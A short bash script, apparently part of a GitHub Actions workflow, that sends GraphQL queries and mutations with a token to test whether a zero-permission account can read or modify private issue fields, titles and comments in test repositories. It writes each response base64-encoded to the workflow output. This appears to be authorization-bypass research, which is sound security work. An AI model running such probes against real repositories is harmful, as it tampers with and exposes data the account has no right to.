#!/usr/bin/env bash
set +e
set -o pipefail
API=https://api.github.com
i=0
run() { local label="$1"; local body="$2"; local resp b64
  resp=$(curl -s -m 20 -H "Authorization: bearer $GH_TOKEN" -H 'Content-Type: application/json' -X POST "$API/graphql" -d "$body")
  b64=$(printf '%s|%s' "$label" "$resp" | base64 -w0)
  i=$((i+1)); printf 'r%d=%s\n' "$i" "$b64" >> "$GITHUB_OUTPUT"
}
j() { python3 -c 'import json,sys;print(json.dumps({"query":sys.argv[1]}))' "$1"; }
run I0 "$(j '{viewer{login databaseId}}')"
run LEAK-control "$(j '{repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){issueFieldValues(first:20){totalCount}}}}')"
run LEAK-primed "$(j '{repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){viewerCanSetFields issueFieldValues(first:20){totalCount}}}}')"
run W-field-set-pub "$(j 'mutation{setIssueFieldValue(input:{issueId:"I_kwDORspX2c8AAAABjxG8kQ",issueFields:[{fieldId:"IFD_kgDOAmmK5w",dateValue:"2091-04-19"}]}){clientMutationId}}')"
run PRIV-read "$(j '{repository(owner:"tooforg",name:"test-1-read"){issue(number:1){title issueFieldValues(first:10){totalCount}}}}')"
run PRIV-field-set "$(j 'mutation{setIssueFieldValue(input:{issueId:"I_kwDOWBVYEs8AAAABjxk-Jg",issueFields:[{fieldId:"IFD_kgDOAmmK5w",dateValue:"2091-04-21"}]}){clientMutationId}}')"
run PRIV-field-create "$(j 'mutation{createIssueFieldValue(input:{issueId:"I_kwDOWBVYEs8AAAABjxk-Jg",issueField:{fieldId:"IFSS_kgDOAmmK6Q",singleSelectOptionId:"IFSSO_kgDOBDibMg"}}){clientMutationId}}')"
run PRIV-updateIssue "$(j 'mutation{updateIssue(input:{id:"I_kwDOWBVYEs8AAAABjxk-Jg",title:"test 1 tampered private"}){issue{id title}}}')"
run PRIV-comment "$(j 'mutation{addComment(input:{subjectId:"I_kwDOWBVYEs8AAAABjxk-Jg",body:"test 1 zero-perm private comment"}){commentEdge{node{id}}}}')"
run REPO-see "$(j '{repository(owner:"tooforg",name:"public-test-repo"){viewerCanSeeIssueFields}}')"
run REPO-see-primed "$(j '{repository(owner:"tooforg",name:"public-test-repo"){viewerCanSeeIssueFields issue(number:167){issueFieldValues(first:20){totalCount}}}}')"
run ORG-fields "$(j '{organization(login:"tooforg"){issueFields(first:20){totalCount nodes{name visibility}}}}')"
